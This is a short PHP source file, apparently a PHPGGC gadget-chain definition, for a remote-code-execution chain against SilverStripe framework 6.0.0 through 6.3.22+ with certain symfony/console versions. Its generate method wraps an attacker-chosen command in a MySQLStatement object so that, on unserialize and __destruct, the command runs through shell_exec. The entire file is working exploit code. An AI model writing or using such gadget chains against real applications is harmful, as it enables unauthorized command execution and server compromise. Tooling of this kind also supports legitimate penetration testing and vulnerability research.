<?php

namespace GadgetChain\Silverstripe;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '6.0.0 <= 6.3.22+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'silverstripe/framework with symfony/console >= 6.4.27, >= 7.3.5 or >= 8.0.0.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \SilverStripe\ORM\Connect\MySQLStatement($parameters['command']);
    }
}
